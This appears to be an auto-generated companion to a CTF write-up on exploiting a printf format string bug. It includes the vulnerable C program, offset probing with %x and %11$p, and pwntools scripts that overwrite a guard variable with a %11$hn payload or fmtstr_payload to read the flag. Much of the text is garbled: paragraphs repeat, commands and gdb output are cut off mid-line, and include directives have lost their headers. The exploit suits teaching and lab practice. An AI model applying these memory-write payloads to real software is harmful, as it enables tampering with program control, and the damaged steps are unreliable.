# Format String

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8A48BABB3FC7F6A6`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/Format String/variable-value-overwrite.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/Format%20String/variable-value-overwrite.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Collection
**Difficulty:** 

## Description

As we already know what format string bug is, we are going to see it in action by overwriting a variable value and changing the flow of the program. The source code of this program is:- We know that we have to overwrite the denyFlag in order to read a flag, so to do that we will tae advantage of %n specifier to printf to write a value to denyFlag. We need to get the address of denyFlag, since PIE is disabled we will have a static address of the variable denyFlag. Let's check the address in gdb.

## Concept

As we already know what format string bug is, we are going to see it in action by overwriting a variable value and changing the flow of the program. The source code of this program is:- We know that we have to overwrite the denyFlag in order to read a flag, so to do that we will tae advantage of %n specifier to printf to write a value to denyFlag. We need to get the address of denyFlag, since PIE is disabled we will have a static address of the variable denyFlag. Let's check the address in gdb.

## Objective

Reproduce the documented solution for Format String and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Format String: Variable Value Overwrite
- Offset Determining
- Offset Determining (command 2)
- Pwning

## Tools

python, pwntools, gdb, file, git

## Phases

### analysis: Format String: Variable Value Overwrite

As we already know what format string bug is, we are going to see it in action by overwriting a variable value and changing the flow of the program. The source code of this program is:- We know that we have to overwrite the denyFlag in order to read a flag, so to do that we will tae advantage of %n specifier to printf to write a value to denyFlag. We need to get the address of denyFlag, since PIE is disabled we will have a static address of the variable denyFlag. Let's check the address in gdb.

```c
// gcc -m32 -no-pie level2.c -o level2

#include 
#include 
#include 
#include 

#define BUF_LEN 64
int denyFlag = 0;

int main(int argc, char** argv) 
{
    char buffer[BUF_LEN];

    setvbuf(stdin, 0, 2, 0);
    setvbuf(stdout, 0, 2, 0);

    printf("Give me something to say!\n");
    fflush(stdout);
    fgets(buffer, BUF_LEN, stdin);
    printf(buffer);

    if(denyFlag){
        puts("Wow, you got it!");
        system("cat ./flag.txt");   
    }else{
        puts("As my friend says,\"You get nothing! You lose! Good day, Sir!\"");
    }

    return 0;
}
```

**Expected:** warning: ~/.gdbinit.local: No such file or directory
Reading symbols from level2...(no debugging symbols found)...done.
GEF for linux ready, type `gef' to start, `gef config' to configure
78 commands loaded for GDB 8.1.0.20180409-git using Python engine 3.6
[*] 2 commands could not be loaded, run `gef missing` to know why.
gef➤  shell subl level2.py
gef➤  i variables 
All defined variables:

Non-debugging symbols:
0x08048718  _fp_hw
0x0804871c  _IO_stdin_used
0x0804879c  __GNU_EH_FRAME_HDR
0x08048890  __FRAME_END__
0x08049f08  __frame_dummy_init_array_entry
0x08049f08  __init_array_start
0x08049f0c  __do_global_dtors_aux_fini_array_entry
0x08049f0c  __init_array_end
0x08049f10  __JCR_END__
0x08049f10  __JCR_LIST__
0x08049f14  _DYNAMIC
0x0804a000  _GLOBAL_OFFSET_TABLE_
0x0804a02c  __data_start
0x0804a02c  data_start
0x0804a030  __dso_handle
0x0804a034  __TMC_END__
0x0804a034  __bss_start
0x0804a034  _edata
0x0804a040  stdin
0x0804a040  stdin@@GLIBC_2.0
0x0804a044  stdout
0x0804a044  std

### analysis: Offset Determining

So, given AAAA is stored at 11. To check it, we can use the $ specifier to access the specific index. So, 11 is the index of the input given, let's move on.

Documented artifact:
d4mianwayne@oracle:~/Pwning/fmt$ ./level2 
Give me something to say!
AAAA-%x-%x-%x-%x-%x-%x-%x-%x-%x-%x-%x-%x-%x-%x-%x
AAAA-40-f7f1a5c0-0-0-c30000-0-ff909e94-0-0-0-41414141-2d78252d-252d7825-78252d78-2d78252d
As my friend says,"You get nothing! You lose! Good day, Sir!"

### analysis: Offset Determining (command 2)

So, given AAAA is stored at 11. To check it, we can use the $ specifier to access the specific index. So, 11 is the index of the input given, let's move on.

Documented artifact:
d4mianwayne@oracle:~/Pwning/fmt$ ./level2 
Give me something to say!
AAAA-%11$p
AAAA-0x41414141
As my friend says,"You get nothing! You lose! Good day, Sir!"

### analysis: Pwning

Our payload will look like:- Let's write the payload to a file named exp so we can debug it in gdb Payload: d4mianwayne@oracle:~/Pwning/fmt$ python -c 'import struct; print(struct.pack(" exp Running it in gdb:- We have successfully overwritten the denyFlag vaue. Understanding The Payload The payload was p32(denyFlag_address) + "%11$hn" and we have written 4 bytes, now we know the usage of %n, what we did here is we given the denyFlag address and then we used the %11$hnto write a byte at that add

Documented artifact:
----------------------------------------
| packed target address | offset '$hn' |
----------------------------------------

**Expected:** gef➤  r  mov eax, ds:0x804a04c
$eflags: [zero carry parity adjust SIGN trap INTERRUPT direction overflow resume virtualx86 identification]
$cs: 0x0023 $ss: 0x002b $ds: 0x002b $es: 0x002b $fs: 0x0000 $gs: 0x0063 
─────────────────────────────────────────────────────────────────────────────────────────────── stack ────
0xffffcf80│+0x0000: 0x00000000	 ← $esp
0xffffcf84│+0x0004: 0x00c30000
0xffffcf88│+0x0008: 0x00000000
0xffffcf8c│+0x000c: 0xffffd094  →  0xffffd260  →  "/home/d4mia
...
d4mianwayne@oracle:~/Pwning/fmt$ python3 level2.py 
[+] Starting local process './level2': pid 15685
[*] Switching to interactive mode
L\xa0\x04
Wow, you got it!
Hello World
[*] Process './level2

### analysis: Pwning (command 2)

Our payload will look like:- Let's write the payload to a file named exp so we can debug it in gdb Payload: d4mianwayne@oracle:~/Pwning/fmt$ python -c 'import struct; print(struct.pack(" exp Running it in gdb:- We have successfully overwritten the denyFlag vaue. Understanding The Payload The payload was p32(denyFlag_address) + "%11$hn" and we have written 4 bytes, now we know the usage of %n, what we did here is we given the denyFlag address and then we used the %11$hnto write a byte at that add

```python
from pwn import *

target = 0x0804a04c

payload = p32(target)
payload += b"%11$hn"

p = process("./level2")
pause()
p.sendlineafter(b"!\n", payload)
p.interactive()
```

**Expected:** gef➤  r  mov eax, ds:0x804a04c
$eflags: [zero carry parity adjust SIGN trap INTERRUPT direction overflow resume virtualx86 identification]
$cs: 0x0023 $ss: 0x002b $ds: 0x002b $es: 0x002b $fs: 0x0000 $gs: 0x0063 
─────────────────────────────────────────────────────────────────────────────────────────────── stack ────
0xffffcf80│+0x0000: 0x00000000	 ← $esp
0xffffcf84│+0x0004: 0x00c30000
0xffffcf88│+0x0008: 0x00000000
0xffffcf8c│+0x000c: 0xffffd094  →  0xffffd260  →  "/home/d4mia
...
d4mianwayne@oracle:~/Pwning/fmt$ python3 level2.py 
[+] Starting local process './level2': pid 15685
[*] Switching to interactive mode
L\xa0\x04
Wow, you got it!
Hello World
[*] Process './level2

### analysis: Alternative Way: Pwntools

There is a function in pwntools that will automatic generate a payload if the offset to that address is known:- Running it:-

```python
from pwn import *

target = 0x0804a04c

#payload = p32(target)
#payload += b"%11$hn"

payload = fmtstr_payload(11, {target: 4})

p = process("./level2")
p.sendlineafter(b"!\n", payload)
p.interactive()
```

**Expected:** d4mianwayne@oracle:~/Pwning/fmt$ python3 level2.py 
[+] Starting local process './level2': pid 15719
[*] Switching to interactive mode
   @L\xa0\x04
Wow, you got it!
Hello World
[*] Process './level2' stopped with exit code 0 (pid 15719)
[*] Got EOF while reading in interactive
$ 
[*] Got EOF while sending in interactive

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/Format String/variable-value-overwrite.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/Format%20String/variable-value-overwrite.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
